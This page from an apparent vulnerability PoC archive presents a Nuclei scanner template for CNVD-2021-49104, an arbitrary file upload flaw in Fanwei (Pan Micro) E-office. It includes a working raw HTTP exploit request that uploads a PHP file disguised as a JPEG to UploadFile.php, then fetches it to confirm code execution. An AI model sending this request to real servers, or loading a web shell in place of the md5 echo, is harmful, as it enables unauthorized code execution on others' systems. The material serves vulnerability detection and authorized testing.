---
title: 'CNVD-2021-49104: Pan Micro E-office File Uploads'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: Pan Micro E-office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-49104.yaml
biupoc_url: https://poc.biu.life/ti/YP6PLUw01QfIY_U9hjPN7yNWMgwJMFZMAtNQXh3ugwawiHoy7SNwdsolx9EsVqkyoyyaC2jGRrOisbTONtU0x3ruExlAER1j
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49104
- https://github.com/M0ge/CNVD-2021-49104-Fanwei-Eoffice-fileupload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34046
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-49104.yaml
- https://blog.csdn.net/dreamthe/article/details/121729226
- https://zhuanlan.zhihu.com/p/440161981
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://developer.aliyun.com/article/824786
- https://ta0ing.github.io/article/b8b3650.html
- https://vulncheck.com/advisories/fanwei-eoffice-file-upload
---

# CNVD-2021-49104: Pan Micro E-office File Uploads

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YP6PLUw01QfIY_U9hjPN7yNWMgwJMFZMAtNQXh3ugwawiHoy7SNwdsolx9EsVqkyoyyaC2jGRrOisbTONtU0x3ruExlAER1j) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pan Micro E-office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Pan Wei Micro E-office version running allows arbitrary file uploads from a remote attacker.

## PoC

```yaml
id: CNVD-2021-49104

info:
  name: Pan Micro E-office File Uploads
  author: pikpikcu
  severity: critical
  description: The Pan Wei Micro E-office version running allows arbitrary file uploads from a remote attacker.
  remediation: Pan Wei has released an update to resolve this vulnerability.
  reference:
    - https://chowdera.com/2021/12/202112200602130067.html
    - http://v10.e-office.cn
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:L
    cvss-score: 9.9
    cwe-id: CWE-434
  metadata:
    max-request: 2
  tags: cnvd2021,cnvd,pan,micro,fileupload,intrusive,vuln

variables:
  string: "{{randstr}}"

http:
  - raw:
      - |
        POST /general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo&userId= HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=e64bdf16c554bbc109cecef6451c26a4

        --e64bdf16c554bbc109cecef6451c26a4
        Content-Disposition: form-data; name="Filedata"; filename="{{randstr}}.php"
        Content-Type: image/jpeg

        <?php echo md5("{{string}}");?>

        --e64bdf16c554bbc109cecef6451c26a4--
      - |
        GET /images/logo/logo-eoffice.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(string)}}'
      - type: word
        part: body
        words:
          - "94d01a2324ce38a2e29a629c54190f67"

      - type: status
        status:
          - 200
# digest: 490a0046304402203465153101703fca8c5db4323925029c5d78cc5d2d70d8b71530b910c67cbcf802204100f7a85902eae8f1564a72fba281d583381e8cf27a8bed82714de87c84cd90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-49104-pan-micro-e-office-file-uploads.yaml`](../../pocs/2025/2025_cnvd-2021-49104-pan-micro-e-office-file-uploads.yaml)


## 参考链接

- https://www.cnvd.org.cn/flaw/show/CNVD-2021-49104
- https://github.com/M0ge/CNVD-2021-49104-Fanwei-Eoffice-fileupload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34046
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-49104.yaml
- https://blog.csdn.net/dreamthe/article/details/121729226
- https://zhuanlan.zhihu.com/p/440161981
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://developer.aliyun.com/article/824786
- https://ta0ing.github.io/article/b8b3650.html
- https://vulncheck.com/advisories/fanwei-eoffice-file-upload
